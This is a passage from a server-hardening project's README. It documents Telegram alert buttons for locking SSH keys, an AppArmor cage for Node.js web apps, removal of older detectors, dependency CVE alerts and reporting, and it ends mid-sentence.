### Three programs, each with rights of its own

The buttons are built so that the part that takes in what people send
through Telegram cannot decide what happens on the server.

1. **The sender** (it sends the alerts already). When an alert can have
   a button, it writes down what that button would do, from the
   server's own facts: which login, which key, which service.
2. **The listener** (`auto-sec-buttons.service`). It asks Telegram
   whether a button was pressed. It checks the chat and who pressed,
   asks for the second tap, and writes a small order: "this account
   pressed button X". It can write into its own two folders and nowhere
   else, and it cannot change what a button does.
3. **The acting program** (`/usr/local/sbin/auto-sec-act`). It has no
   network. It takes the order, reads what to do from the sender's
   record, **never from the order**, checks everything again, and acts.

So a press can only say "button X". What X does was fixed by the server
when the alert went out. SECURITY.md says what each of the three can
read and write.

How the listener asks: one question at a time, which Telegram may keep
open for up to 50 seconds, then the next one. The connection goes out
from the server. No port is opened.

### Locking a key, and how to undo

Locking a key deletes nothing. The key's line in the key file becomes a
comment:

```
# auto_sec locked this key (2026-12-03 14:05:11 UTC, button 3f9c2a71): ssh-ed25519 AAAA... someone@laptop
```

Every other byte of the file stays as it was. To put things back, on
the server:

```bash
sudo auto-sec-act list              # what the buttons did in the last 30 days, and what can be undone
sudo auto-sec-act undo 3f9c2a71     # the code is in the result message
```

- `undo` puts the key lines back and takes the block off the address.
- A key that `undo` puts back sends no new "A new SSH key can log in"
  alert. The break-in watcher lists it in its note about auto_sec's own
  changes.
- A service that a button stopped is started by hand:
  `sudo systemctl start <service>`. "Stop" does not disable the
  service: one that starts at boot starts again at the next boot.
- A login that was ended cannot be put back. Log in again.

### What is never stopped, and never locked

Some services never get a "Stop" button, and the acting program refuses
to stop them, whatever an order says:

- SSH and the consoles (`ssh.service`, `getty@...`), and a VPN
  (WireGuard, OpenVPN, Tailscale, strongSwan, ZeroTier): your own way
  in;
- systemd's own units, D-Bus and cloud-init;
- the network;
- the firewall (ufw, nftables, firewalld, csf, Shorewall, ferm and
  others), fail2ban, sshguard and CrowdSec's firewall part: stopping a
  firewall takes its rules away;
- the disks (multipath, iSCSI, LVM, ZFS);
- auto_sec's own units and `auditd`;
- every unit that is not a `.service`.

The full list is `NEVER_STOP` in
[roles/08-detection/files/auto-sec-act](roles/08-detection/files/auto-sec-act).
Add your own with `detection_buttons_never_stop`, for example your
database:

```yaml
detection_buttons_never_stop: ["postgresql.service", "pm2-*.service"]
```

"Not me" never locks a key on your quiet list
(`detection_quiet_ssh_keys`), and never one you name in
`detection_buttons_never_lock`. The login is still ended.

### Is it alive?

- **Every run** reads the status and says it in the plan and in the
  report: `buttons: on, 1 account(s) may press, last answer from
  Telegram <time>`, or `buttons: DEAD (...)` (W08-2).
- On the server: `sudo auto-sec-detect status`.
- The daily message says how many buttons were pressed, and how many
  presses were refused.
- The listener restarts by itself. When it is stopped, killed or
  fails, the message "the watcher was stopped" names its unit. The checker says so again
  within 5 minutes, and it also tells you when a pressed button waits
  and is not acted on, when another program uses the bot, and when the
  listener gets no answer from Telegram for 10 minutes.
- A listener that is down does not make login alerts or break-in alerts
  "dead". They work without it. Only the presses are not heard.
- **The report** shows the last 10 lines of what the buttons did: the
  time, the kind, the Telegram account that pressed and the outcome.
  On the server, `sudo auto-sec-act list` shows what was done in the
  last 30 days.

### What it puts on the server

| What | Where |
|---|---|
| The acting program (root only) | `/usr/local/sbin/auto-sec-act` |
| Three units, and two links that start them at boot | `/etc/systemd/system/auto-sec-buttons.service`, `auto-sec-act.path`, `auto-sec-act.service` |
| Five more lines in the settings | `/etc/auto-sec/detect.conf` |
| The orders the listener writes (root only) | `/var/spool/auto-sec/orders` |
| The listener's own state (root only) | `/var/lib/auto-sec/detect/listen` |
| What each button would do, written by the sender (root only) | `/var/lib/auto-sec/detect/actions` |
| The last logins, written by the sender | `/var/lib/auto-sec/detect/logins.json` |
| What was done, and how to undo it (root only) | `/var/lib/auto-sec/act` |

The plan lists every one of them before the first is written. No
package is installed. No port is opened. ufw is not touched, and
auto_sec adds no firewall rule of its own: "Not me" asks fail2ban to
block the address, the way fail2ban blocks one by itself, and the block
ends with fail2ban's ban time. `auto-sec-act.service` is a short job:
only `auto-sec-act.path` starts it, when an order waits.

### The limits, said plainly

1. **You must see the message and press.** At night that can take
   hours. Nothing here acts by itself.
2. **A button ends what is still running. It does not undo what was
   already done.** A file that was changed stays changed, and data that
   was read is gone. And a service that "Stop" stopped can be started
   again by something else: a timer, a socket, another service that
   needs it, or the next boot. "Not me" ends the login's session. What
   that account started outside its session goes on: a cron job, an
   `at` job, a service of its own (`systemd-run --user`, or a user
   manager that stays after logout). And "Stop" names a whole service:
   "Stop cron.service" stops every cron job on the server, also when
   one account's job caused the alert.
3. **A wrong press on your own login locks your own key**, and can
   block your own address. Your provider's console is then the way in.
   The quiet keys are never locked, and
   `detection_buttons_block: false` turns the address block off.
4. **"Not me" blocks the address of that login** for fail2ban's ban
   time. Another login of yours from the same address is cut off too.
   One exception: when a quiet login from that address is open, or was
   seen lately, the address is not blocked, because it may be your own.
5. **Without fail2ban's `sshd` jail no address is blocked.** The login
   is still ended and the key locked, and the result message says so.
   The plan tells you when the jail is not active (N08-13).
6. **A login that was made with a password:** its session is ended and
   its address blocked. No key is locked, because none was used.
   Change that password. (A server that asks for a key AND a password
   logs such a login as a password login: the key is not locked there
   either. Lock it by hand.)
7. **Two new keys in one alert get no "Lock this key" button.** Nobody
   could tell which key "this" is. Look at the file.
8. **A press that could only be worked on more than 10 minutes later is
   not done**, and its button is used up. The result message says so.
9. **A message has 4 buttons at most.** A button works for 24 hours,
   and once. 200 buttons are kept at most; the oldest go first.
10. **One bot serves the buttons of one server only**, and another
    program that asks Telegram with the same bot stops them (see
    above).
11. **Whoever takes over your Telegram account can press.** Protect
    that account: a second factor, and a look at its open sessions.
12. **Whoever is root on the server can switch the buttons off**, or
    change the programs. The buttons are no defence against root.
13. **The listener is the one program here that takes in what people
    send through Telegram.** It runs as root without root's special
    rights, can write only into its own two folders, cannot reach a
    local socket (so it cannot ask systemd or another service on the
    server for anything), and many places are closed to it. It holds
    the bot's token. Somebody who took it over could press the buttons
    that are there, but not make new ones, could read what root's
    own files show outside the closed places, and could disturb
    root's other programs: the kernel lets one root program signal
    another, so they could stop the SSH server or make the machine
    restart. A listener that does not run as root would close that.
    It is not built yet.
14. **A key file behind a link is left alone.** The acting program
    follows no link on the way to a key file. It asks the SSH server
    where an account's key files are (`sshd -T`) as for a login from
    the server itself: a key file that your `sshd_config` names only
    for some addresses (`Match Address`) is not found. The result
    message says when a key could not be locked.
15. **If the server cannot reach Telegram, no press arrives.** The
    alert itself did not arrive either. The listener sees nothing of
    `/run` but the name resolver's own folders (`/run/systemd/resolve`,
    `/run/resolvconf`). If your `/etc/resolv.conf` is a link to another
    place under `/run`, the listener cannot look up Telegram's name:
    the checker then says that the listener got no answer from
    Telegram.

### Switching it on

1. Make a Telegram bot for this server alone, if it shares one today.
2. Set `detection_buttons: true` in the server's `host_vars`, next to
   `detection_enabled: true`. In a group or a channel also name your
   account in `detection_buttons_users`.
3. Read the plan first (`-e autosec_plan_only=true`). On a server that
   has login alerts and break-in alerts already it looks like this:

   ```
   08 detection: write: folders, root only (0700): /var/spool/auto-sec/orders, /var/lib/auto-sec/detect/listen, /var/lib/auto-sec/detect/actions, /var/lib/auto-sec/act
                 write: /usr/local/sbin/auto-sec-act: the acting program of the buttons
                 replace: /etc/auto-sec/detect.conf (0600): ...; break-in alerts: on; buttons: on; may press: the Telegram account 111111111; never stopped, next to the built-in list: none; never locked, next to the quiet keys: none; "Not me" blocks the address: yes
                 write: /etc/systemd/system/auto-sec-act.service: the acting program's unit (auto-sec-act.path starts it when a pressed button waits; this run does not start it)
                 write: /etc/systemd/system/auto-sec-act.path
                 write: /etc/systemd/system/auto-sec-buttons.service
                 restart: auto-sec-alert.service: the sender (restart)
                 restart: auto-sec-login-watch.service: the journal reader (restart)
                 start: auto-sec-act.path: starts the acting program when a pressed button waits (start at boot) (start)
                 start: auto-sec-buttons.service: the listener of the buttons (start at boot) (start)
                 network-call: from now on, from the server to api.telegram.org: the listener asks whether a button was pressed (one question at a time; Telegram may keep it open for up to 50 seconds, then the next one is asked; outgoing only, no port is opened), answers each press and changes the buttons under that message; and one message says what a pressed button did
                 network-call: one test message now, from the server to api.telegram.org
   ```

   The plan names the accounts that may press by their numbers. Your OK
   for a plan (its id) is an OK for exactly these accounts.
4. Read the notes under the plan: who can press (N08-12), whether
   fail2ban's jail is active (N08-13), which buttons will appear
   (N08-14), and the one bot (N08-15).
5. After the run the listener must answer as running, or the run stops
   and says where to look (M08-8). The alerts are proven before that.
6. Try it. Log in with a key that is not on your quiet list, wait for
   the alert, tap **Not me** and then **No**. Nothing is done, and you
   have seen that your account may press.

### Switching it off, and taking it out

`detection_buttons: false` **switches the buttons off** and removes
nothing. The next run writes `buttons = false` into the settings: no
alert gets a button, the listener asks Telegram nothing, and a tap on
an old button does nothing. The files and the units stay and are kept
up to date, and the plan says so (N08-17).

To take the buttons out, set `detection_buttons: false`, leave
`detection_enabled: true`, and run once with:

```bash
ansible-playbook -i inventory site.yml -l myserver -e detection_buttons_remove=true
```

(With `detection_buttons: true`, or without login alerts on, the run
stops before it changes anything: R08-12.)

- The plan lists every file, link and folder that goes, and the plan id
  and your OK work as for any change.
- The listener is stopped first. The acting program finishes an order
  it is working on before its unit goes.
- Login alerts and break-in alerts stay and keep working. No PAM file
  is touched.
- A file is deleted only while it still carries auto_sec's header line.
- **What a button did stays as it is** (N08-16). A key that was locked
  stays locked: undo it with `sudo auto-sec-act undo CODE` before the
  removal. Afterwards, delete the text in front of the key by hand:
  everything from `# auto_sec locked this key` to the `): ` right
  before the key. An address that was blocked stays blocked until
  fail2ban's ban time is over.
- This removal sends no "being taken out" message of its own. The run's
  test message still comes.
- `-e detection_remove=true` takes out everything at once: login
  alerts, break-in alerts and the buttons.
  `-e detection_breakin_remove=true` leaves the buttons alone; "Stop"
  and "Lock this key" then no longer appear.

### Not in this release

- A button that ends one single program. "Stop" stops the whole
  service.
- The server acting by itself, without your press.
- One bot for the buttons of several servers.

## The cage for a web app (role 12)

Off by default. A web app that runs as root hands a hole in the app the
whole server. The cage gives the app three things instead:

- **an account of its own**, without login;
- **systemd's limits**: no new rights, a `/tmp` of its own, no home
  folders, no devices, and more;
- **a short list** (an AppArmor profile) of what it may start and write.
  It may start `node`. It may write the folders you name. It may read
  what its account may read. Nothing else.

In `mode: refuse` a hole in the app can no longer start a shell, start
a program it brought along, write a cron job or a key, or change the
app's own code. In the try-out (`mode: report`) the list only
reports: a shell or a program it brought along still starts. The
account and systemd's limits count in both modes (the app does not run
as root).

It is made for a Node.js app that one command starts, like Next.js with
`next start`. It is tested with Next.js 16 on Node 22, on Ubuntu 22.04
and 24.04, with a test site that has a hole on purpose.

### What you name

```yaml
cage_enabled: true
cage_sites:
  - name: shop
    dir: /srv/shop
    node: /usr/bin/node
    start: [node_modules/next/dist/bin/next, start, -H, 127.0.0.1, -p, "3000"]
    writable: [.next/cache, .next/server/route-cache]
    secrets: [.env.local]
    mode: report
```

| Field | What it is |
|---|---|
| `name` | A short name. The unit is `auto-sec-cage-<name>.service`, the account `site-<name>` |
| `dir` | The app's folder, as it is built. Not in a home folder and not in `/tmp` |
| `node` | The node program: the real file, not a link (`readlink -f "$(command -v node)"`) |
| `start` | What node starts: a path inside `dir`, then its arguments |
| `writable` | The folders inside `dir` that the app writes while it runs. Not `.next` or `.next/server` themselves, and no folder that holds the program in `start`: the app could rewrite what it runs |
| `secrets` | Files inside `dir` that only root can read today and the app needs, like `.env.local` |
| `mode` | `report` (the try-out) or `refuse`. Default: `report` |
| `account` | Another account name, which starts with `site-` (an account of the app's own, never one that something else uses, like `www-data`). Default: `site-<name>` |
| `active` | `false`: everything is written, the app is not started. Default: `true` |

`start` has no `npm` and no shell in it. `npm start` runs a shell, and
the list refuses shells. Look at `"start"` in your `package.json`: for
`next start -H 127.0.0.1` the list above is the same thing, with next's
own program named in full.

### The try-out first, then refuse

- **`mode: report`** is the try-out. The app runs as its own account
  with systemd's limits. The list refuses nothing: what it would refuse
  goes to the kernel's audit messages (with auditd:
  `/var/log/audit/audit.log`, look for `auto-sec-cage-<name>`). Run like
  this for some days.
- **`mode: refuse`** makes the list refuse, and makes the app's folder
  read-only for the app. The list counts for the running app from the
  moment it is loaded, without a restart. The read-only folder counts
  from the app's next restart, and the plan says so.

systemd's limits have no try-out: they count from the first start. So
check the site yourself after the switch: the pages, a login, a form
that sends mail.

### Switching it on

1. **The app's code should be root's**, and node too:
   `sudo chown -R root:root /srv/shop`. The run stops before it changes
   anything when somebody else than root can change node or a folder on
   the way to it, or the app's folder, a folder above it, or a folder
   above a writable folder (R12-2, R12-5). Files and folders inside the
   app's folder that are not root's, or that everybody may write, do not
   stop the run: the plan's notes count them.
2. Set `cage_enabled: true` and `cage_sites` in the server's
   `host_vars`, with `mode: report`.
3. Read the plan (`-e autosec_plan_only=true`):

   ```
   12 cage:      write: /usr/local/sbin/auto-sec-cage-prepare (root runs it before a caged app starts: it makes the folders the app writes)
                 write: /etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf: systemd writes every system call it refuses for a service into the audit log (the call is still refused; for every service started after this, not only the caged web apps)
                 daemon-reload: systemd (it reads the changed setting in /etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf)
                 user: create system user site-shop (no login shell) for the web app shop
                 write: /etc/apparmor.d/auto-sec-cage-shop: the short list of the web app shop (try-out: it only reports, nothing is refused)
                 reload: AppArmor: the list auto-sec-cage-shop is loaded (try-out: it only reports, nothing is refused; for an app that runs: from this moment)
                 write: /etc/systemd/system/auto-sec-cage-shop.service: the web app shop as site-shop with systemd's limits (try-out: its folder is not read-only yet)
                 write: /srv/shop/.next/cache and what is in it: given to site-shop (chown -R)
                 write: /srv/shop/.next/server/route-cache and what is in it: given to site-shop (chown -R)
                 write: /srv/shop/.env.local: site-shop may read it, and nobody else but root (group site-shop, mode 0640; it stays root's file)
                 enable: auto-sec-cage-shop.service: the web app shop starts at boot
                 start: auto-sec-cage-shop.service: the web app shop (start)
   ```

   The notes under the plan tell you more: a settings file (`.env*`)
   that the app's account cannot read and that is not in `secrets`, and
   files of the app that are not root's.
4. **Stop the old start of the app yourself**, right before the run:
   pm2, or a unit of your own. Take it out of the start at boot too. Two
   copies cannot share one port. Role 12 never stops or restarts an app.
5. Run. The app is started and must stay up for ten seconds. If it does
   not, it is stopped again, and the run shows the app's own last lines
   (M12-2). Whatever started the app before is untouched.
6. After some days with nothing reported that the app needs, set
   `mode: refuse` and run again.

A second run with the same values changes nothing.

### What systemd refuses is written down

systemd's limits refuse some system calls (making a file set-user-ID,
new namespaces, calls a web app never needs). The app gets an error,
and by itself systemd writes nothing down. With
`cage_log_refused_calls: true` (the default) auto_sec adds one setting
for systemd, `/etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf`.
From then on each refused call is still refused, and it leaves one
record in the audit log (`type=SECCOMP`, `code=0x50000`, and `subj=`
names the app's list, like `auto-sec-cage-shop`). With auditd it is in
`/var/log/audit/audit.log`, without it in the kernel's log
(`journalctl -k`).

Said honestly:

- **It is one setting for all of systemd**, not only for the caged
  apps. Every service started after it writes down its refused calls
  too. Most services make none.
- **It counts from a service's next start.** An app that already runs
  writes its records after its next restart; the plan's notes say so,
  with the command. auto_sec does not restart it.
- A healthy app makes very few records (node made one on Ubuntu 24.04,
  at its start, and none on 22.04).
- It needs systemd 248 or newer. A file of that name that is not
  auto_sec's is left alone, and the plan's notes say so.

To switch it off, set `cage_log_refused_calls: false` and run again
(with `cage_enabled: true`): auto_sec removes its file and systemd reads
its settings again. A service that runs keeps writing records until its
next restart.

### After a new build

Before a build, remove the app's writable folders. Then build as root,
as before. Then restart the app. For the example above:

```bash
sudo rm -rf /srv/shop/.next/cache /srv/shop/.next/server/route-cache
# now build as root, as before (for Next.js: next build)
sudo systemctl restart auto-sec-cage-shop
```

Why: the folders in `writable` belong to the app's account. Somebody
who got into the app could have put links or a prepared build cache
there. A build as root would follow those links and trust that cache.
The build is slower without its cache.

A writable folder with data that must stay (uploads) cannot be removed
like that. It should not be one the build uses: keep it outside
`.next`.

Before each start a small helper of root's makes the writable folders
again and gives the app's account what is in them. It never follows a
link.

### What it puts on the server

| What | Where |
|---|---|
| The app's unit, and a link that starts it at boot | `/etc/systemd/system/auto-sec-cage-<name>.service` |
| The short list | `/etc/apparmor.d/auto-sec-cage-<name>` |
| The helper (root only writes it) | `/usr/local/sbin/auto-sec-cage-prepare` |
| systemd's setting that writes down refused calls (`cage_log_refused_calls`) | `/etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf` |
| The account | `site-<name>`: a system account without login and without a home folder |

It changes two things of the app's own: the folders in `writable` go to
the app's account, and each file in `secrets` gets the app's group and
mode 0640 (it stays root's file). No package is installed. No port is
opened. A file of that name that is not auto_sec's is never replaced
(R12-4), and an account that exists is never changed (R12-3).

### What the cage tells you

With the break-in alerts on (`detection_enabled: true` and
`detection_breakin: true`), the watcher reads what the list and systemd
report and sends it to your Telegram chat. A message looks like this:

```text
auto_sec cage alert: myserver
The cage of the web app shop would have refused (try-out mode: nothing was stopped):
- start a program: /usr/bin/dash (12 times)
- start a program: /usr/bin/id (12 times)
24 times in all.
time: ...
If this is the app's normal work, its list needs this. If not, somebody may be using a hole in the app.
```

In `mode: refuse` it says "refused". The first message comes about 20
seconds after the app's last report (at most a minute after its first);
what follows is collected and told 10 minutes later, then at most once
an hour, with counts. Something the app did not do in the last day is
told sooner, at most 3 times an hour. Two things are only counted, not
told: the one call a healthy node makes at its start (`clone3`), and the
files a program merely reads that the app started in try-out mode (its
start is told, and so is what it starts and writes). Without the break-in alerts the
plan says that nothing tells you, and the reports stay in the kernel's
log. `sudo auto-sec-breakin cage` lists what each app's cage reported.

### The limits, said plainly

1. **Code that runs inside the app can still do what the app does**:
   read its secrets, use its database, send mail, call out to the
   internet. In `mode: refuse` the cage stops the step after that: a
   shell, a new program, a way to stay on the server.
2. **The app may read what its account may read.** The list does not
   hide files that everybody may read.
3. **Outgoing connections are not limited.**
4. **It is per app, and you name the folders.** A rule that is too
   tight breaks a feature until you loosen it. The try-out is there to
   find that out first.
5. **The messages need the break-in alerts.** Without them the list
   and systemd report to the audit log only. In try-out mode a message
   tells what got through; it did not stop it. Whoever is root can
   switch the reports off.
6. **AppArmor must be on** (it is on Ubuntu), and systemd must be 249 or
   newer (Ubuntu 22.04 and later). Otherwise the run stops before it
   changes anything (R12-1).
7. **A cage message is a signal, not proof.** The watcher counts a
   report for an app by the name of its list alone. Any account on the
   server can start a program under a loaded list, so it can make
   reports that read as the app's, and use up the limits below.
8. **A message holds a sample.** At most 8 lines for each part, 40
   kinds in one collection, 3 early messages an hour, 100 kinds kept for
   each app. A flood of made-up reports can push a real one out of a
   message and out of what `auto-sec-breakin cage` keeps. The audit log
   (or `journalctl -k`) is the full record.
9. **Some reports are lost without a word.** The watcher notices only
   what is lost at its own socket. What the kernel drops before that
   (its queue is full, a rate limit) is not told. To get these reports
   the watcher may read every audit record of the server; it takes only
   the two kinds about a cage.

### Going back

**When the site is down, the fast way is by hand.** Stop the cage's
unit, take it out of the start at boot, and start the app the old way:

```bash
sudo systemctl stop auto-sec-cage-shop
sudo rm /etc/systemd/system/multi-user.target.wants/auto-sec-cage-shop.service
```

The old start works as before: root can still read and write everything.
Then set `cage_enabled: false` (or `active: false` for that app), or the
next run starts the cage's unit again.

If somebody may have been in the app, take another order: stop the
cage's unit, run the removal below, and remove the app's writable
folders (as in "After a new build"). Only then start the app the old
way. As root it would follow links and read files that were put into
those folders.

**Then one run takes the rest out.** Keep the app in `cage_sites`
(auto_sec needs its folders), set `cage_enabled: false`, and run once
with:

```bash
ansible-playbook -i inventory site.yml -l myserver --tags cage -e cage_remove=all
```

Or name one app, and keep the others in their cage:
`-e cage_remove=shop` (several: `shop,blog`). Then take its entry out of
`cage_sites`. `cage_enabled: false` alone removes nothing.

Each app must be stopped first. Role 12 never stops an app: while one
still runs, the run stops before it changes anything (R12-10). The plan
lists everything that goes:

```
12 cage:      reload: AppArmor: the list auto-sec-cage-shop is taken out of the kernel
              write: /srv/shop/.next/cache and what is in it: given back to root (what site-shop owns in there; no link is followed), and nobody but root may write in there (no access lists)
              write: /srv/shop/.next/server/route-cache and what is in it: given back to root (what site-shop owns in there; no link is followed), and nobody but root may write in there (no access lists)
              write: /srv/shop/.env.local: only root may read it again (group root, mode 0600)
              remove: /etc/systemd/system/multi-user.target.wants/auto-sec-cage-shop.service: the web app shop no longer starts at boot
              remove: /etc/systemd/system/auto-sec-cage-shop.service: the unit of the web app shop
              remove: /etc/apparmor.d/auto-sec-cage-shop: the short list of the web app shop (and AppArmor's stored copy of it in /var/cache/apparmor, if there is one)
              remove: /usr/local/sbin/auto-sec-cage-prepare (root ran it before a caged app started; no caged web app is left)
              remove: /etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf: systemd no longer writes the system calls it refuses into the audit log (no caged web app is left; a service that runs keeps writing them until its next restart)
              daemon-reload: systemd (it forgets auto-sec-cage-shop.service; it reads the changed setting in /etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf)
```

The helper and systemd's setting for refused calls go with the last
caged app: while the unit file of another one is still there, they stay,
and a note says so. A file of auto_sec's name that is not auto_sec's is
never removed (R12-4). A second run with the same switch changes nothing.

What stays:

- **The account** (`site-shop`). Role 12 never deletes an account. The
  plan's notes say so; `sudo userdel site-shop` removes it.
- **The app's files.** The folders the app wrote are root's again,
  nobody but root may write in them, and their access lists (ACLs) are
  cleared (a note says so when `setfacl` is not installed). Links in
  them stay as they are: a note counts them. Its settings files are for
  root only (mode 0600). If the app ran as another account than root
  before, give its folders and its settings files back to that account
  yourself (`sudo chown -R <account>: <folder>`).
- A folder or a file that is not safe to touch (a folder above it that
  others can change, a link, a file with a second name) is left as it
  is. The plan's notes name it, with the command.

auto_sec does not start the app again. Start it your own way.

### Not there yet

- An app that pm2 starts, kept under pm2.
- Apps in Docker.

## The detectors of auto_sec 0.1–0.5 (roles 08 and 09)

auto_sec 0.1–0.5 installed auditd rules, a ransomware canary, a
5-minute audit-log scan and three Python detectors (reverse-shell,
recon-burst and an experimental SSH login watcher). Some of them did not
work as documented:

- the ransomware canary never alerted (it stopped after the first file
  event);
- the 5-minute audit scan found events only on its first run;
- the recon detector fires on every auto_sec run.

Details are in [issue #18](https://github.com/pythonistastic/auto_sec/issues/18).
Earlier versions of this README described them as working protection;
that was not accurate.

Since 0.6, auto_sec:

- installs none of them, and deletes none of them;
- no longer deletes `/etc/audit/rules.d/hardening.rules` (0.3–0.5
  deleted it, even when it was yours);
- warns when 0.1–0.5's audit rules or detectors are still on a server
  (W08-1, W09-1), and lists detector variables that do nothing;
- stops before it gathers facts if the old detectors run in `active`
  mode (R00-3), because they would end the run's own SSH session.

### Removing the 0.1-0.5 detection suite

auto_sec does not remove the old detectors for you. On a server where
the warnings appear, as root:

1. Stop and remove the detector services:

   ```bash
   systemctl disable --now login-watcher recon-watch revshell-scan ransomware-canary
   rm -f /etc/systemd/system/login-watcher.service /etc/systemd/system/recon-watch.service \
         /etc/systemd/system/revshell-scan.service /etc/systemd/system/ransomware-canary.service
   systemctl daemon-reload
   ```

2. Remove their folders. `/opt/watcher/watcher.conf` and (in 0.1–0.2)
   files in `/opt/detect` hold your Telegram bot token; consider changing
   the token too.

   ```bash
   rm -r /opt/watcher /opt/detect
   ```

   `/var/log/sentinel` holds the incident files the detectors wrote. Keep
   or delete it as you like.
3. Remove the 5-minute audit scan from root's crontab: `crontab -e`, then
   delete the line `#Ansible: audit alert scan` and the line below it.
4. Remove auto_sec's audit rules. Check what is loaded first
   (`auditctl -l`), then:

   ```bash
   rm /etc/audit/rules.d/90-autosec.rules   # 0.3-0.5
   augenrules --load                        # reloads ALL your audit rules
   ```

   On a server set up by 0.1–0.2, the file is
   `/etc/audit/rules.d/hardening.rules`, but only when the W08-1 warning
   names it: a `hardening.rules` of your own has the same name.
   0.3–0.5 deleted any `hardening.rules`, including yours; it can come
   back only from your backups.
5. The detector variables (`watcher_*`, `revshell_*`, `recon_*`,
   `ssh_pattern_watcher_enabled`) can go from your `host_vars`.

auditd, inotify-tools, audispd-plugins and rsyslog stay installed; remove
them only if nothing else of yours uses them.

## CVE watch — know when your stack becomes vulnerable

**Off by default** (`cve_watch_enabled: false`). When it is on, it adds
a daily timer that runs as root, and once a day it sends the names and
versions of your app's packages to an outside service, `api.osv.dev`.
That is your choice to make, so auto_sec never turns it on by itself,
not even on a new server.

To turn it on, point `app_dir` at your app's folder on the server (it
must exist):

```yaml
cve_watch_enabled: true
app_dir: "/opt/myapp"            # the folder with your lockfiles
cve_watch_min_severity: "high"   # low | moderate | high | critical
cve_watch_hour: 6                # daily, +random <1h
```

Every day, role 11 reads your app's dependency lockfiles, asks
[OSV.dev](https://osv.dev) whether those exact versions have advisories,
and alerts with the **minimal safe upgrade** and a copy-pasteable fix:

```
CVE WATCH [prod-1]
2 new vulnerable dependencies (1 critical, 1 high).
Also 5 pending OS security updates.

[CRITICAL] next 13.4.0 - CVE-2025-29927
  Authorization bypass in Next.js middleware
  fix: npm install next@13.5.9
```

It adds **no third-party binary** to the server — the scanner is stdlib
Python. The only outbound calls are HTTPS to `api.osv.dev` (already
allowed under `egress_lockdown`). auto_sec writes its files only where
they are absent or auto_sec's own, and starts the timer without
`systemctl enable`.

Supported lockfiles: `package-lock.json` (npm), `requirements.txt`
(PyPI), `composer.lock` (Packagist), `go.mod` (Go). Anything present but
unsupported (`yarn.lock`, `poetry.lock`, `Cargo.lock`, …) is **listed in
the report as unscanned**, so coverage is never silently partial.

`min_severity` starts at **high** on purpose: a first scan of a real app
can surface dozens of findings, and an alert channel nobody reads is
worse than no alerts. Lower it once you've triaged the backlog. The full
list — every severity — is always written to
`/var/log/sentinel/cve-report-*.txt`. Findings are alerted once, so a
daily timer doesn't re-nag you about the same CVE.

A cve-watch timer that 0.2–0.5 turned on stays when
`cve_watch_enabled` is false; the run prints the commands to remove it.

### Turning findings into a pull request (Tier 2)

Patching a dependency **on the server is temporary** — your next deploy
overwrites it. The fix belongs in your repo, so `scripts/cve-pr.sh`
scans a checkout, bumps each vulnerable package to the lowest version
that fixes every advisory against it, and opens a PR:

```bash
./scripts/cve-pr.sh --repo ~/code/my-app --min-severity critical --dry-run
```

Run it on your workstation or in CI — **not on the production server**.
Opening a PR needs a token with write access, and a token on an
internet-facing box is exactly what an intruder harvests first. The
on-server scanner stays read-only and credential-free by design. Copy
[examples/cve-pr-workflow.yml](examples/cve-pr-workflow.yml) into your
app repo to run it weekly in GitHub Actions.

**What this does not do.** It won't auto-patch your app. A version bump
can break a build at 3am with nobody watching, and without your tests
there's no way to know it didn't. OS security packages *are* patched
automatically (role 01, via `unattended-upgrades`) precisely because
distros backport fixes without changing APIs — app dependencies don't
get that guarantee. Findings are also matched by **version, not
reachability**: a CVE in a package you never call still gets reported, so
expect some triage.

## The report

Role 10 writes `reports/security-report-<server>.md` on **your own
computer** (0600, in a 0700 folder), never on the server, and not in
`--check`. It states only what the run measured: updates, the effective
SSH settings, fail2ban and the ufw state, and what login alerts and
break-in alerts said about themselves during the run. With break-in
alerts on it also lists what the watcher learned so far: which service
starts which program. With the buttons on it says how many accounts may
press (a count, not their numbers) and shows the last 10 lines of what
the buttons did. For the cage of a web app (role 12) it says, for each
app, what role 12 read at the end of its work: runs in its cage (in
try-out mode or refusing), set up but not running, taken out; and
whether it starts at boot. The report runs last, after every other
layer. Everything else says "not
checked by auto_sec". Lines for `client_name`, `client_domain` and
`report_prepared_by` are left out when they are not set. Old
`/root/security-report-*.md` files from 0.1–0.5 stay on the servers;
remove them yourself.

## Paranoia levels

Set `paranoia_level` in `host_vars/<server>.yml`:

- `standard`: SSH port open and rate-limited (when auto_sec turned ufw
  on), fail2ban when chosen
- `high`: also installs and starts fwknop (Single Packet
  Authorization). **The SSH port stays visible**, exactly as in standard
  mode. Hiding it behind a knock returns in a later release. Needs
  `fwknop_pcap_intf`.

**Before enabling `high`**, confirm you have provider console (VNC)
access as break-glass. You do not need the knock client yet; to get
ready for later, see
[roles/04-fwknop/CLIENT-SIDE.md](roles/04-fwknop/CLIENT-SIDE.md).

## Backups you can trust

- Encrypted **client-side** with [age](https://age-encryption.org)
  before upload — the private key never touches the server. The wizard
  generates the keypair and tells you where to stash the private half.
- The B2 application key has **no delete permission** and the bucket
  keeps versions, so ransomware with root on the box still can't
  destroy backup history. Retention pruning happens via B2 lifecycle
  rules in the account console, never from the server.
- `restore-test/monthly-restore.yml` runs on **your ops machine**:
  pulls the latest backup, decrypts, restores into a scratch Postgres
  container, sanity-checks, reports to Telegram, destroys. Schedule it
  monthly. A backup you have never restored is a hope, not a backup.
- Layer 07 has never run against a real B2 bucket (see the
  [retrospective](docs/RETROSPECTIVE.md)).

## Secrets policy

Never commit: `host_vars/*` (except the example), `inventory/*` (except
the example), `secrets/`, `reports/`, age private keys, B2 keys or
fwknop keys. The `.gitignore` enforces this — don't fight it. For team
setups, use `ansible-vault` for the values in host_vars.

## Repo layout

```
site.yml                 master playbook: checks, plan, then roles 01→11
group_vars/all.yml       global defaults, override per server
host_vars/<server>.yml   per-server config + secrets (gitignored)
inventory/<server>.yml   connection details (gitignored)
scripts/bootstrap.sh     installs deps, runs the wizard
scripts/configure.sh     interactive config generator
restore-test/            monthly backup restore verification
roles/00-plan            the plan, plan id and approval
roles/01..11-*           the layers
roles/autosec-apt        the shared package check
docs/ssh-port.md         how to move the SSH port by hand
tests/                   lab tests (no root) and live tests (CI runners only)
```

## Known limitations

- **auto_sec is a personal research project.** Several parts are tested
  only in a lab (real package code, run without root). The live tests,
  including the full runs `full-adopt-live` and `full-new-live`, ran on
